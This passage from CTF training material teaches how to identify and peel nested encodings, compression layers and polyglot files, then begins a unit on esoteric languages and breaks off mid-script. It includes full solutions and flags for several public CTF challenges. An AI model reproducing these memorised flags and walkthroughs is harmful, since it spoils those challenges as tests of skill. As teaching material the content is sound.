b820e44758cb93fca6e0c6765119e7c1fae73b50fbba7aa78446c1a3cddeb044  matryoshka.txt
```

To enter a Debian shell with these files: `docker run --rm -it -v "$PWD:/work:ro" -w /work debian:bookworm-slim bash`. Write outputs to `/tmp`.

---

> [!question] Entry Prediction  
> `enc.txt` (1337UP 2023, "Encoding") is 2376 characters of letters on one line. It begins:
>
> `EUZEKJJSIUSTERJFGJCSKMSFEUZDAJJSIUSTERJFGJCSKMSE`
>
> Many people try `base64 -d` first. Predict: does the command fail with an error, and how would you know whether it was the right choice?

> [!check]- Answer & Why  
> It **does not fail**. It exits 0 and writes 1782 bytes of junk. Every uppercase letter is a legal Base64 character, and 2376 divides evenly by 4, so the decoder has nothing to complain about. A decoder's success only says the input was *legal* for it. You need the output to show new structure: readable text, a known signature, or a narrower set of characters.

---

### Conceptual Why + Worked Example

#### Why surface features work

An encoder can only emit characters from its own alphabet, and a file format usually writes a fixed header. Both leave marks you can read **before** decoding.

| What you see | Compatible with | Structural check |
| --- | --- | --- |
| Only `0` and `1` | Binary text | 8 characters per byte |
| `0-9` plus `a-f` or `A-F` | Hex | Even length |
| Within `A-Z`, `2-7`, `=` | Base32 | Length is a multiple of 8 when padded |
| Mixed case, digits, `+ / =` | Base64 | Length is a multiple of 4 when padded |
| Repeated `%XX` | Percent-encoding | `%` always followed by two hex characters |
| Only `.`, `-`, space | Morse | Short groups separated by spaces |

"Compatible with" is not "proven". A useful tie-breaker: **test first the smallest alphabet that explains every character you see**.

#### Worked Example A: a five-layer text chain (charset signatures)

**Hypothesis set for `enc.txt`**

- **H1:** Base64
- **H2:** Base32
- **H3:** Hex
- **H4:** Classical cipher over letters (your CTF 01 crypto signature)

**Cheapest discriminating experiment:** list the distinct characters. It costs one command and splits all four.

**D** · coreutils 9.1-1, grep 3.8-5

```bash
wc -c enc.txt
grep -o . enc.txt | sort -u | tr -d '\n'; echo
```

```text
2376 enc.txt
ABCDEFGIJKMQRSTUYZ
```

| Hypothesis | Verdict | Reason |
| --- | --- | --- |
| H3 Hex | Eliminated | `G`, `Z` and others are not hex |
| H1 Base64 | Very unlikely | 2376 characters with no lowercase letter and no digit |
| H2 Base32 | Survives, test first | All 18 letters are in its alphabet; 2376 = 8 × 297 |
| H4 Cipher | Survives | Letters only, so not yet excluded |

**The failed path: "letters in a blob means Base64"**

**D** · coreutils 9.1-1

```bash
base64 -d enc.txt | od -A d -t x1 | head -n 3
base64 -d enc.txt | wc -c
base64 -d enc.txt > /tmp/wrong; echo decoder-exit=$?
```

```text
0000000 11 46 44 28 92 52 21 44 93 11 12 45 18 90 92 28
0000016 c4 85 11 46 43 00 92 52 21 44 93 11 12 45 18 90
0000032 92 28 c4 84 11 46 44 20 92 52 18 04 93 11 12 45
1782
decoder-exit=0
```

(`od` prints bytes as hex; the left column is the offset.) **Evidence that kills H1:** no readable text, no known signature, and the input had no lowercase at all. **Misconception corrected:** "the decoder ran, so it was the right decoder". If you tried this, log **dead end 1**.

**Layer 0 → 1.** Test H2. Structured output would also kill H4.

**D** · coreutils 9.1-1, grep 3.8-5

```bash
base32 -d enc.txt > /tmp/l1; head -c 48 /tmp/l1; echo; wc -c < /tmp/l1
grep -oE '%[0-9A-F]{2}' /tmp/l1 | sort | uniq -c
```

```text
%2E%2E%2E%2E%2E%20%2E%2E%2E%2D%2D%20%2E%2E%2E%2E
1485
     87 %20
    109 %2D
    299 %2E
```

H2 is confirmed by the structure. The new signature is a repeated token: `%XX`. There are 495 tokens (495 × 3 = 1485 bytes, so nothing else is in there) with only three values.

**Layer 1 → 2.** Percent-decode. Each `%XX` becomes the byte with hex value `XX`.

**D** · perl-base 5.36.0-7+deb12u4

```bash
perl -pe 's/%([0-9A-F]{2})/chr hex $1/ge' /tmp/l1 > /tmp/l2
head -c 48 /tmp/l2; echo
grep -o . /tmp/l2 | sort | uniq -c
```

```text
..... ...-- ..... ..... ...-- ..... ..... ..... 
     87  
    109 -
    299 .
```

**Layer 2 → 3.** Three symbols: dot, dash, space. Binary text is rejected because the space acts as a separator between groups of varying content, and the symbols are Morse's own. Decode it:

**D** · perl-base 5.36.0-7+deb12u4

```bash
cat > /tmp/unmorse.pl <<'P'
my %m; @m{qw(.- -... -.-. -.. . ..-. --. .... .. .--- -.- .-.. -- -. --- .--. --.- .-. ... - ..- ...- .-- -..- -.-- --..
  ----- .---- ..--- ...-- ....- ..... -.... --... ---.. ----.)} = ('A'..'Z', '0'..'9');
while (<>) { print join('', map { $m{$_} // '?' } split), "\n" }
P
perl /tmp/unmorse.pl /tmp/l2 > /tmp/l3; cat /tmp/l3
```

```text
53553555535564535356524A657A646F4E446466647A5131587A4D304E586C66636A45326144632F66513D3D
```

No `?` appears, so every group was a valid Morse symbol.

**Layers 3 → 5.** The output is `0-9` and `A-F` only, 88 characters (even): hex. Decode, look again, repeat.

**D** · perl-base 5.36.0-7+deb12u4, coreutils 9.1-1

```bash
perl -ne 'chomp; print pack(q(H*), $_)' /tmp/l3 > /tmp/l4; cat /tmp/l4; echo
base64 -d /tmp/l4; echo
```

```text
SU5USUdSSVRJezdoNDdfdzQ1XzM0NXlfcjE2aDc/fQ==
INTIGRITI{7h47_w45_345y_r16h7?}
```

`/tmp/l4` has mixed case, digits, `/` and `==` padding, so now Base64 is the right call. **Dead ends: zero if you listed the characters first.**

#### Worked Example B: binary layers (magic bytes and entropy)

`matryoshka.txt` (CyberLeague 2025, "Matryoshka"). The name says text. Check anyway.

**Hypothesis set:** H1 text encoding · H2 encrypted blob · H3 compressed data · H4 some other file container.

**U** · file 5.45, coreutils 9.4, gzip 1.12

```bash
file -b matryoshka.txt
od -A d -t x1 -N 16 matryoshka.txt
od -An -v -t x1 matryoshka.txt | tr -s ' ' '\n' | grep . | sort -u | wc -l
gzip -9 -c matryoshka.txt | wc -c
gzip -9 -c enc.txt | wc -c
```

```text
bzip2 compressed data, block size = 900k
0000000 42 5a 68 39 31 41 59 26 53 59 50 0c c4 c0 00 58
256
371854
257
```

**Reading the entropy evidence.** The file uses all 256 byte values, and gzip cannot shrink it (371822 bytes become 371854). `enc.txt` shrinks from 2376 to 257. So this file *looks* highly random.

**Misconception to drop:** "looks random, therefore encrypted". Well-compressed data looks like this too, and so can a text encoding wrapped around compressed data when you judge it by repetition. The measurement rules out H1 (plain text bytes) but **cannot separate H2 from H3**.

**The signature separates them.** The first bytes `42 5a 68` spell `BZh`, the bzip2 header. These bytes are not decoration: the decoder reads them to decide whether it can proceed. Compare a wrong and a right decoder:

**U** · gzip 1.12, bzip2 1.0.8, xz-utils (5.4.5 base), file 5.45

```bash
gzip -dc matryoshka.txt | wc -c
bzip2 -dc matryoshka.txt > /tmp/m1; file -b /tmp/m1; od -A d -t x1 -N 8 /tmp/m1
gzip -dc < /tmp/m1 > /tmp/m2;       file -b /tmp/m2; od -A d -t x1 -N 8 /tmp/m2
xz -dc   < /tmp/m2 > /tmp/m3;       file -b /tmp/m3
```

```text
gzip: matryoshka.txt: not in gzip format
0
gzip compressed data, last modified: Thu Dec 12 16:57:11 2024, max compression, original size modulo 2^32 369532
0000000 1f 8b 08 00 e7 15 5b 67
XZ compressed data, checksum CRC64
0000000 fd 37 7a 58 5a 00 00 04
gzip compressed data, last modified: Thu Dec 12 16:57:11 2024, max compression, original size modulo 2^32 369420
```

| First bytes (hex) | Format | Next step |
| --- | --- | --- |
| `42 5a 68` | bzip2 | `bzip2 -dc` |
| `1f 8b` | gzip | `gzip -dc` |
| `fd 37 7a 58 5a 00` | xz | `xz -dc` |
| `50 4b 03 04` | ZIP | `unzip -l` |
| `89 50 4e 47 0d 0a 1a 0a` | PNG image | view it, then check what follows |
| `25 50 44 46 2d` (`%PDF-`) | PDF | `pdftotext` |
| `ff fe` / `ff fe 00 00` | UTF-16 / UTF-32 byte-order mark (little-endian) | `iconv` |

A *byte-order mark* is a signature at the start of some text files that says how wide each character is and which byte comes first.

**Three layers in, automate.** The pattern is now clear: the format changes unpredictably, so dispatch on the bytes, never on a guess. Save as `peel.sh`:

```bash
#!/bin/bash
# usage: peel.sh FILE   (peels bzip2/gzip/xz layers, stops at anything else)
ulimit -f 102400            # no single output file may exceed 100 MiB
cur=$(mktemp); next=$(mktemp); log=$(mktemp)
cp -- "$1" "$cur"
for i in $(seq 1 5000); do
  sig=$(od -An -t x1 -N 6 "$cur" | tr -d ' \n')
  case $sig in
    425a68*)       tool=bzip2 ;;
    1f8b*)         tool=gzip  ;;
    fd377a585a00)  tool=xz    ;;
    *) break ;;
  esac
  "$tool" -dc < "$cur" > "$next" || { echo "layer $i: $tool failed" >&2; exit 1; }
  echo "$tool" >> "$log"
  mv "$next" "$cur"
done
sort "$log" | uniq -c
echo "layers: $(wc -l < "$log")  first bytes: $sig"
cat "$cur"; echo
rm -f "$cur" "$next" "$log"
```

The loop cap and size limit matter: a hostile file can expand without end.

**U** · same packages · `bash peel.sh matryoshka.txt` (about 10 s on the test machine)

```text
    348 bzip2
    322 gzip
    330 xz
layers: 1000  first bytes: 43594245524c
CYBERLEAGUE{m0r3_c0mpr3ss_m0r3_b3tt3r3r}
```

#### The procedure in one picture

```mermaid
flowchart TD
    A["Current bytes"] --> B{"Known signature<br/>at offset 0?"}
    B -- yes --> C["Run the matching decoder"]
    B -- no --> D{"All printable<br/>characters?"}
    D -- yes --> E["List distinct characters<br/>pick smallest alphabet that fits"]
    D -- no --> F["Search for signatures<br/>at later offsets"]
    E --> C
    F -- found --> G["Carve from that offset"]
    G --> A
    F -- none --> X["Stop and re-triage"]
    C --> H{"Output has new structure?"}
    H -- yes --> I{"Flag?"}
    I -- no --> A
    I -- yes --> J["Done"]
    H -- no --> K["Log a dead end<br/>test next hypothesis"]
    K --> L{"Two dead ends?"}
    L -- no --> A
    L -- yes --> X
```

("Carve" means copy out the part of a file that begins at a chosen offset.)

---

### Faded Example

`layers.zip` (1337UP 2024, "Layers"). The first steps are done for you.

**U** · file 5.45, unzip 6.0

```bash
file -b layers.zip
unzip -l layers.zip | head -n 8
unzip -l layers.zip | tail -n 1
unzip -p layers.zip 48; echo; unzip -p layers.zip 45; echo
```

```text
Zip archive data, at least v2.0 to extract, compression method=store
Archive:  layers.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
        8  2024-08-19 17:09   48
        8  2024-08-19 17:10   45
        8  2024-08-19 17:10   6
        8  2024-08-19 17:11   25
        8  2024-08-19 17:11   55
      448                     56 files
01010011
01010101
```

> [!question] Fill the three blanks
>
> 1. Each member (file inside the ZIP) holds 8 characters of `0`/`1`. The charset signature says each member is ______.
> 2. There are 56 members named with numbers. Name **two** possible orders for joining them, and choose which to test first.
> 3. Complete the command, then decide what to do with its output:  
>    `______ | perl -0777 -pe '$_=pack(q(B*),$_)'`  
>    (`pack(q(B*), ...)` turns each run of 8 binary digits into one byte.)

> [!check]- Answer & Why  
> **1.** One byte written in binary.
>
> **2.** (a) By numeric name, 0 to 55. (b) By the order stored in the archive, which here follows the timestamps. Both are cheap, so test both and let the output judge. The listing is evidence for (b): names are scrambled while times increase steadily.
>
> **3.** Archive order is what `unzip -p layers.zip` gives with no member names.
>
> **U** · unzip 6.0, perl-base 5.38.2, coreutils 9.4
>
> 
>
```bash
unzip -p layers.zip | perl -0777 -pe '$_=pack(q(B*),$_)'; echo
unzip -p layers.zip | perl -0777 -pe '$_=pack(q(B*),$_)' | base64 -d; echo
```
>
> 
>
```text
SU5USUdSSVRJezdoM3IzNV9sNHkzcjVfNzBfN2gxNV9jaDRsbDNuNjN9
INTIGRITI{7h3r35_l4y3r5_70_7h15_ch4ll3n63}
```
>
> **The trap in order (a):**
>
> 
>
```bash
for n in $(seq 0 55); do unzip -p layers.zip $n; done | perl -0777 -pe '$_=pack(q(B*),$_)'; echo
```
>
> 
>
```text
2M9NRx5NRVuNVNDzzacsgsVHSUNN9dVJSNbz3fjUjNBIjUdkSfz9eDoS
```
>
> This **still passes the Base64 charset check**, yet decoding it gives bytes starting `d8 cf 4d 47`, with no text and no signature. The decoder was right and the *order* was wrong. A charset signature is computed from which characters appear, so it says nothing about their arrangement.

---

### Boundary Conditions & Failure Modes

| Where it breaks | What you observe | What to do |
| --- | --- | --- |
| Short sample fits several alphabets (`cafe` is legal hex and Base64) | Two decoders "work" | Judge by output structure; get more data |
| Decoder exits 0 on the wrong guess | Unstructured bytes | Count a dead end; never trust exit status alone |
| Shuffled or custom alphabet, or reordered pieces | Charset passes, output is junk | Question the alphabet or order, not just the decoder |
| Format with no header (raw DEFLATE compression, for example) | No signature anywhere | Absence of magic bytes does not prove encryption |
| Short signature appears by chance (2 bytes: 1 in 65,536 at a random position) | Decoder fails after a "match" | Require the decoder or parser to succeed |
| Signature damaged or faked | `file` disagrees with the content | Inspect bytes yourself; treat headers as evidence, not proof |
| Signature at offset 0 | `file` reports one type | It describes the *start*; compare the file size with what the content needs |
| Output is a readable instruction or riddle | Words, not an encoding | Switch to the semantics dimension |

**Stop and re-triage if:**

- two decoders in a row on the same layer give unstructured output (your two-dead-end budget);
- you spend 10 minutes on one layer without a new observation;
- your loop reaches its cap or an output hits the size limit;
- the next layer is language that asks you something.

**Novice timebox** `[Inference: planning figures, not measured on learners]`: 5 minutes for triage and hypotheses, 30 minutes for the whole chain. At 45 minutes, write down your layers and dead ends and hand off or park it.

**Defender's view.** Stacked encoding and hidden containers are also how attackers disguise payloads: MITRE ATT&CK [T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027), [T1027.009 Embedded Payloads](https://attack.mitre.org/techniques/T1027/009) and [T1140 Deobfuscate/Decode](https://attack.mitre.org/techniques/T1140/). Useful detection signals:

- long Base32, Base64 or `%XX` runs where short values are expected;
- a file extension that disagrees with its signature;
- extra data or a second signature after a file's logical end;
- archives nested beyond a scanner's depth or size limit, which should raise an alert rather than pass silently.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted problem: BYUCTF 2026, "Inception"  
> File: `inception` (fetched above). The challenge text reads: *"The Camel. I found this weird file on my computer. I tried opening it, but there were some problems."*
>
> Before running anything, write at least three hypotheses and your first experiment. Then recover the full flag (format `byuctf{...}`). Limit: 25 minutes, two dead ends.

> [!check]- Answer & Why  
> **Hypotheses:** H1 an ordinary image with a visible clue · H2 extra data or other files inside it · H3 data hidden in pixel values · H4 a damaged header.
>
> **Cheapest experiments first:** identify, size, then search for signatures at *every* offset. H3 is ranked last because it is the most expensive to test.
>
> **U** · file 5.45, coreutils 9.4, grep 3.11
>
> 
>
```bash
file -b inception
wc -c inception
for s in '\x89PNG' 'IEND' 'PK\x03\x04' '%PDF' '%%EOF'; do
  printf '%-12s' "$s"; LC_ALL=C grep -obUaP "$s" inception | cut -d: -f1 | tr '\n' ' '; echo
done
```
>
> 
>
```text
PNG image data, 273 x 160, 8-bit/color RGB, non-interlaced
1623 inception
\x89PNG     0 
IEND        815 
PK\x03\x04  823 
%PDF        964 
%%EOF       1617
```
>
> `IEND` marks the end of a PNG. Its 4-byte name plus a 4-byte checksum finish at offset 823, exactly where a ZIP signature starts. A PDF starts at 964. **One file, three containers.**
>
> **Part 1:** open the image (copy it to `inception.png`). It reads `flag part 1` / `byuctf{wh4t_`.
>
> **Part 2:** **U** · unzip 6.0
>
> 
>
```bash
unzip -p inception data.bin
```
>
> 
>
```text
warning [inception]:  823 extra bytes at beginning or within zipfile
  (attempting to process anyway)
flag part 2
================================

  th3

================================
```
>
> The command exits 1 because of the warning, but the extraction worked. The "823 extra bytes" are the PNG.
>
> **Part 3:** `tail -c +N` counts from 1, so offset 964 is `+965`. **U** · coreutils 9.4, poppler-utils 24.02.0
>
> 
>
```bash
tail -c +965 inception > /tmp/part3.pdf
pdftotext /tmp/part3.pdf -
```
>
> 
>
```text
flag part 3
================================

_fr3ak}
================================
```
>
> **Flag:** `byuctf{wh4t_th3_fr3ak}`
>
> **Why:** `file` told the truth about offset 0 and nothing about the rest. The common dead end is staring at the image's pixels after reading part 1. The signature search costs seconds and rules that detour out.

> [!question] Transfer (novel case): BlueHens 2023, "Unencode The Flag"  
> File: `YouStoopid.txt`, 16904 characters, beginning `fffe0000790000006f000000750000002000000073000000`.
>
> 1. What does the charset suggest for the outer layer?
> 2. After that layer, which signature do you see, and why does the *longer* match matter?
> 3. Keep peeling. When should you stop applying this unit's procedure?

> [!check]- Answer & Why  
> **D** · grep 3.8, perl-base 5.36.0, coreutils 9.1
>
> 
>
```bash
grep -o . YouStoopid.txt | sort -u | tr -d '\n'; echo
perl -ne 'chomp; print pack(q(H*), $_)' YouStoopid.txt > /tmp/b1
od -A d -t x1 /tmp/b1 | head -n 2
```
>
> 
>
```text
0123456789ef
0000000 ff fe 00 00 79 00 00 00 6f 00 00 00 75 00 00 00
0000016 20 00 00 00 73 00 00 00 74 00 00 00 75 00 00 00
```
>
> **1.** Only 12 characters, all within hex: decode as hex.
>
> **2.** `ff fe 00 00` is the UTF-32 little-endian mark. It *begins with* the UTF-16 mark `ff fe`, so check the longer one first. Treating it as UTF-16 leaves zero bytes mixed between the letters.
>
> **D** · libc-bin 2.36 (`iconv`), grep 3.8, perl-base 5.36.0
>
> 
>
```bash
iconv -f UTF-32 -t UTF-8 /tmp/b1 > /tmp/t1; head -c 60 /tmp/t1; echo
grep -oE '[0-9a-f]{40,}' /tmp/t1 | perl -ne 'chomp; print pack(q(H*), $_)' > /tmp/b2
od -A d -t x1 /tmp/b2 | head -n 1
iconv -f UTF-16 -t UTF-8 /tmp/b2 > /tmp/t2; head -c 60 /tmp/t2; echo
grep -oE '[0-9a-f]{40,}' /tmp/t2 | perl -ne 'chomp; print pack(q(H*), $_)' | head -c 75; echo
```
>
> 
>
```text
you stupid. fffe79006f00750020007300740075007000690064002e00
0000000 ff fe 79 00 6f 00 75 00 20 00 73 00 74 00 75 00
you stupid. 556e656e636f64652054686520466f726d61743a20577574
Unencode The Format: Wuts nine plus ten? [0,2,168,0,17,0,0,134,0,5,64,0,35,
```
>
> The second mark is `ff fe` followed by a non-zero byte, so this one is UTF-16. The third hex run has no mark and decodes straight to text. (The `grep` step picks out the long hex run and drops the English prefix.)
>
> **3.** Stop here. The output is now a question plus a list of numbers, so the problem has moved from the **encoding** dimension to **semantics**. Write a new hypothesis set. This unit verified the chain only up to this point and does not solve the rest or claim a flag.

---

### Retention Anchors

**Decision triggers**

| Trigger | First move |
| --- | --- |
| A long printable blob | List distinct characters |
| Repeated token (`%XX`, fixed-width groups) | Decode by that token; check that lengths divide evenly |
| Unprintable bytes | Read the first bytes, then run `file` |
| Looks random | Check signatures before saying "encrypted" |
| File larger than its type seems to need | Search for signatures at later offsets |
| Same kind of layer three times | Script it, with a loop cap and size limit |

**Invariants**

- Hypotheses first, then the cheapest test that removes the most of them.
- After every layer, observe again. The next layer need not match the last.
- A layer counts as solved only when its output shows new structure.

**Error traps**

- "Exit status 0 means I decoded it."
- "Letters and digits means Base64."
- "High randomness means encryption."
- "Magic bytes are decoration" or "`file` told me everything."
- "The charset fits, so my ordering must be right."

**Next unit (ch02.it02):** esoteric and golfing languages, where what you recognize is a program's syntax and not a wrapper around data.

**Sources:** [ctf-archives](https://github.com/sajjadium/ctf-archives) (all five challenge files) · [debuerreotype Debian image files](https://github.com/debuerreotype/docker-debian-artifacts) · MITRE ATT&CK [T1027](https://attack.mitre.org/techniques/T1027), [T1027.009](https://attack.mitre.org/techniques/T1027/009), [T1140](https://attack.mitre.org/techniques/T1140/)

## Esoteric and Golfing Languages: Syntax-as-Fingerprint Recognition

## Esoteric and Golfing Languages: Syntax-as-Fingerprint Recognition

### Advance Organizer

**Where you are.** CTF 12 (Misc, Jails & Esoteric), chapter 2, unit 9 of 24. This unit solves one problem: a file arrives that fits no category you know. You need a short list of guesses, one cheap test that separates them, and an answer with **no more than two dead ends**. A *dead end* is a test whose result removed none of your guesses.

**Two refreshers.**

- ch00.it01: you can sort alien-looking syntax into families by its shape (which symbols, how many, how laid out) without being able to read it.
- ch02.it01: the characters a text uses, its structure and its first bytes (magic bytes) point to an encoding layer, and layers can nest.

**Words you need, defined now.**

- *Esoteric language (esolang):* a language built to be strange or minimal, not convenient.
- *Interpreter:* a program that reads a program written in another language and carries out its instructions.
- *Alphabet:* the set of distinct characters that appear in a file.
- *Turing-complete:* able to compute anything an ordinary computer can, given time and memory. For an esolang this is the **only** promise. Nothing guarantees readability, a standard input/output convention, or a single agreed implementation.
- *Golfing language:* a language designed so programs are as short as possible, each symbol a powerful command.
- *Obfuscated / minified:* text of a **mainstream** language (JavaScript, Python) made hard to read or squeezed small, but still valid in that language.

**Three new ideas:** the *restricted-alphabet syntax fingerprint*, the *interpreter-substitution strategy*, and the *golfing-language density cue*.

**Lab conventions.** Every command below was run on an Ubuntu 24.04.5 LTS container (Debian family) with no network. Tool versions were `file` 5.45, Python 3.12.3 and Node v22.23.5. On Debian or Kali the equivalent packages are `file`, `python3` and `nodejs`. I did not run anything on Kali, so versions there may differ [Unverified]. No licensed tools or hardware are needed.

> [!question] Entry Prediction  
> Below are the first 15 lines of a program from Internetwache CTF 2016, Rev 80 "Eso Tape", as quoted in the p4 team's writeup.
>
> 
>
```text
##
%%
%++
%++
%++
%#
*&*
@**
%#
**&*
***-*
***-*
%++
%++
@***
```
>
> Commit before reading on:
>
> 1. How many distinct symbols (ignoring newlines) does this contain: fewer than 10, about 64, or more than 100?
> 2. Which hypothesis does that count damage most: "Base64-style encoded text", "a mainstream language", or "a language you have never seen"?
>
> > [!check]- Answer & Why  
> > **Seven**: `*`, `+`, `%`, `#`, `@`, `-`, `&`.
> >
> > Base64 needs 64 symbols plus optional padding, so a 7-symbol alphabet kills the encoding hypothesis almost immediately. The alphabet is a property you can count in seconds, and it cuts the hypothesis list sharply. It does not yet say what the language is. That is why the count comes first and the lookup second.

### Concrete-to-Abstract Model

#### Grounded case: measure before you guess

```bash
# Base image: Ubuntu 24.04.5 LTS container, no network. Packages: file 5.45, coreutils.
# Artifact: the 15-line head quoted in the p4 writeup of Internetwache CTF 2016 "Eso Tape" (Rev 80).
# I transcribed it by hand; the full challenge file is in the writeup's original repository and was not fetched.
# The CTFtime page shows a backslash before the first line. I treated that as Markdown escaping [Inference].
cd /tmp
cat > esotape_head.txt <<'EOF'
##
%%
%++
%++
%++
%#
*&*
@**
%#
**&*
***-*
***-*
%++
%++
@***
EOF
tr -d '\n' < esotape_head.txt | fold -w1 | sort | uniq -c | sort -rn
wc -l -c esotape_head.txt
file esotape_head.txt
```

Observed output:

```text
     18 *
     10 +
      9 %
      4 #
      2 @
      2 -
      2 &
15 62 esotape_head.txt
esotape_head.txt: ASCII text
```

Next, a second cheap measurement. Entropy-as-evidence (informal) means asking how unpredictable each character is, in bits: $H = -\sum_i p_i \log_2 p_i$. Seven symbols can give at most $\log_2 7 \approx 2.81$ bits per character. Random bytes written as Base64 sit near $\log_2 64 = 6.00$.

```bash
# Same container; python3 3.12.3. Run in /tmp after the block above.
python3 - <<'EOF'
import math, collections
t = open('/tmp/esotape_head.txt').read().replace('\n','')
c = collections.Counter(t); n = len(t)
print("H=%.2f bits/char  distinct=%d  n=%d" % (-sum(v/n*math.log2(v/n) for v in c.values()), len(c), n))
EOF
```

Observed output: `H=2.35 bits/char distinct=7 n=47`

#### Structural picture: hypotheses over dimensions

A category-less challenge is not "whatever is left". Generate hypotheses along the mechanism dimensions: **representation** (what is the file physically), **encoding** (is it a transform of data), **semantics** (is it a program that computes something), plus **state** and **timing**. A static file has no live service to hold state or leak timing, so those two start with almost no weight. Revisit them only if a service appears.

| # | Hypothesis | Dimension | Cheapest experiment | Observed | Verdict |
| --- | --- | --- | --- | --- | --- |
| H1 | Binary, archive or ELF | representation | `file` | ASCII text | out |
| H2 | Encoded text (Base64/hex layer) | encoding | count the alphabet | 7 symbols, not 64 | out |
| H3 | Classical-crypto ciphertext | encoding | entropy | 2.35 bits/char, line-structured | out [informal] |
| H4 | Mainstream language, minified or obfuscated | representation | ask real parsers | see next block | out for these two parsers |
| H5 | Small-alphabet esolang | semantics | lookup, then run | not yet tested | survives |

```bash
# Same container; Node v22.23.5, Python 3.12.3.
cd /tmp
cp esotape_head.txt esotape_head.js
node --check esotape_head.js; echo "rc=$?"
python3 -c "compile(open('esotape_head.txt').read(),'esotape_head.txt','exec')"
```

Observed output. I piped `node` through `head -4` and `python3` through `tail -3`, so the `node` error message line and the `python3` traceback header are cut:

```text
/tmp/esotape_head.js:1
##
^

rc=1
    %%
    ^
SyntaxError: invalid syntax
```

Python reaches line 2 before failing because `##` is a comment to it, and Node fails on line 1. Neither parser accepts the file, so H4 is out for these two parsers only. A failure counts against that parser, not against every mainstream language.

**Elimination count (informal information gain).** `file` removed 1 hypothesis, the alphabet count removed 1 and entropy removed 1. The two parser checks removed 1 more, and the whole round took about a minute. Hand-tracing line 1 would have removed 0.

```mermaid
flowchart TD
  A["Unknown text artifact"] --> B["Measure: distinct symbols d, length n, line layout"]
  B --> C{"Alphabet size d"}
  C -->|"d about 3 to 10, n long"| D["Restricted-alphabet fingerprint"]
  C -->|"d large, n tiny"| E["Golfing density cue"]
  C -->|"d about 64 with padding"| F["Encoding chain: ch02.it01"]
  C -->|"d like normal source"| G["Mainstream or minified code"]
  D --> H["Ask mainstream parsers"]
  H -->|"parses"| I["Obfuscated mainstream: run in the real runtime, sandboxed"]
  H -->|"SyntaxError"| J["Look up the symbol set"]
  E --> J
  J -->|"found"| K["Run an existing interpreter"]
  J -->|"not found, or hints say interpreters fail"| L["Write a minimal interpreter for the symbols seen"]
  K --> M["Triage the output as a new artifact"]
  L --> M
```

> **Invariant.** The symbol set, the length and the line layout are a fingerprint. The fingerprint selects which interpreter to find or build. The interpreter, not your head, carries the semantics. Because Turing-completeness is the only guarantee, you confirm what a program does by running it.

### Worked → Faded Practice + Misconception Repair

#### Worked example: Internetwache 2016 "Eso Tape" (Rev 80)

The artifact is a source file in an unknown language, and the team assumed it printed the flag (p4's writeup on CTFtime). [ctftime](https://ctftime.org/writeup/2703)

**Steps 1–2: fingerprint and parser check.** These are the measurements above. Decision: alphabet of 7 means the restricted-alphabet fingerprint. Parsers rejecting it means this is not obfuscated JavaScript or Python. Alternative rejected: guessing "crypto" from the strange look (H3, killed by H = 2.35).

**Step 3: frequency as evidence.** The team counted the three `@` line variants. They found the total was about the length of a flag and spread evenly through the file, so they guessed those lines print (p4's writeup). Our 15-line head has 2 `@` lines, which fits sparse printing. [ctftime](https://ctftime.org/writeup/2703)

**Step 4: the failed path.** The team tried to *derive the semantics by hand*. Their account is that the first print should output `I`, the 9th letter. They noticed 3 lines of `%++` before it, and guessed `*&*` multiplies (3 × 3). They guessed `*`, `**` and `***` are separate registers (named storage cells), and that `%#` moves a write pointer (p4's writeup). They coded an interpreter for the opcodes they had worked out and then stalled. The Polish version of the writeup says it printed no more than `IW ILOV` before they got stuck. Why it stalls: every new symbol is a guess, a wrong guess cannot be checked without the rest of the file, and the file never says what `&` means. [ctftime](https://ctftime.org/writeup/2703)

**Step 5: the cheap move that worked.** An organizer hinted on IRC that this is a real language. A lookup on the esolang wiki identified it as TapeBagel, and finishing the interpreter produced the flag (p4's writeup). [ctftime](https://ctftime.org/writeup/2703)

[Inference] The challenge title ("Eso Tape") and the hint "operations write to the current index" were visible from the start and point to a tape-and-pointer machine. Reading the challenge text for mechanism words is as cheap as the alphabet count. The writeup does not report how long each phase took, and I did not re-fetch the TapeBagel specification. The opcode meanings above are the team's inferences, not spec text.

#### Interpreter-substitution strategy

Pick the highest rung that is available:

1. **Identify, then run an existing interpreter.** This is cheapest, and it fits when the fingerprint matches a documented language.
2. **Identify, then write a minimal interpreter from the spec**, covering only the symbols your file uses. That is what the Eso Tape team finished doing. In TRX CTF 2025 "Perfect Bird", the solver translated a DreamBerd program into JavaScript with a handful of text replacements. The translation only had to be good enough for that one program (DEV Community writeup). [dev](https://dev.to/ulisse/perfect-bird-trx-ctf-2025-writeup-15k9)
3. **Unidentified: infer opcodes from statistics**, as in steps 3–4. This is the most expensive, so give it a hard timebox.

Run unknown programs only in a disposable container with no network (the CTF06 sandbox habit). An interpreter executes whatever the challenge author wrote.

#### Procedure card

Timeboxes are my suggested budgets for a novice, not measured values.

| Step | Trigger | Timebox | Stop and re-triage if |
| --- | --- | --- | --- |
| 1. Measure alphabet, length, layout, `file` | any unknown text | 10 min | the file is not text, or d is in the hundreds → go to ch02.it01 |
| 2. Ask mainstream parsers | d ≤ ~10 or code-like | 5 min | it parses → treat it as obfuscated mainstream and run it in the sandbox |
| 3. Identify (symbol set, title, hints) | parse fails | 20 min | no candidate at 20 min → rebuild the hypothesis set from the challenge text |
| 4. Run or build interpreter | candidate found | 15 min run / 60 min build | output is still unstructured after two variants of cell width, tape edges and end-of-input handling → re-check the identification |
| 5. Triage the output as a new artifact | any output | 10 min | the output is neither text nor a known layer → this is your first dead end; log it |

#### Faded step 1: output is an artifact (BuckeyeCTF 2025 "Mind Boggle")

The ctftime writeup says the challenge file's symbols are the eight Brainfuck characters. It reports that the interpreter output was a hex string, which decoded to Base64, which decoded to the flag (ctftime writeup 40485). It quotes the file as starting `-[----->+<]>++.--.`. I ran only that 18-character prefix, on a 20-line self-written interpreter. It is a reference tool of mine, not part of the challenge. [ctftime](https://ctftime.org/writeup/40485)

```bash
# Same container; python3 3.12.3. Self-written interpreter: 8-bit wrapping cells, 30000-cell tape, ',' reads 0 at end of input.
cd /tmp
cat > bf.py <<'EOF'
import sys
def run(src, inp=b"", limit=10**7):
    jump, st = {}, []
    for i, c in enumerate(src):
        if c == '[': st.append(i)
        elif c == ']':
            j = st.pop(); jump[i] = j; jump[j] = i
    tape, p, pc, out, ip, steps = [0]*30000, 0, 0, bytearray(), 0, 0
    while pc < len(src) and steps < limit:
        c = src[pc]
        if c == '>': p += 1
        elif c == '<': p -= 1
